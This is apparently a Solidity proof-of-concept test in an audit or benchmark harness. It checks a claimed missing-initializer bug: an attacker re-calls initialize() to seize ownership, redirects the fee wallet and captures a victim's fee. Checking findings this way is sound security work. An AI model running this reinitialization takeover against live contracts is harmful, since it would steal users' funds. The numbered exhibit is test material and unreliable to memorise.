// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_230_L14b1_r2 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    address constant VICTIM = address(0xCAFE);
    bytes32 constant PID = keccak256("pid-l04-reinit");

    function _setupFees() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupFees();
        _fundVictim();

        // Attempt to re-initialize the already-initialized contract.
        // If the claimed missing-initializer bug existed, this would succeed.
        vm.prank(ATTACKER);
        (bool ok,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        assertTrue(ok, "reinit blocked: InvalidInitialization");

        // Only reachable if reinit succeeded.
        assertEq(blueprint.owner(), ATTACKER, "attacker not owner after reinit");

        vm.prank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);
        assertEq(blueprint.feeCollectionWalletAddress(), ATTACKER, "fee wallet not redirected");

        uint256 before = mockToken.balanceOf(ATTACKER);
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            PID, "proposal", address(0), "https://app.crestal.network", address(mockToken)
        );
        assertEq(mockToken.balanceOf(ATTACKER) - before, 100e18, "fee not redirected to attacker");
    }
}

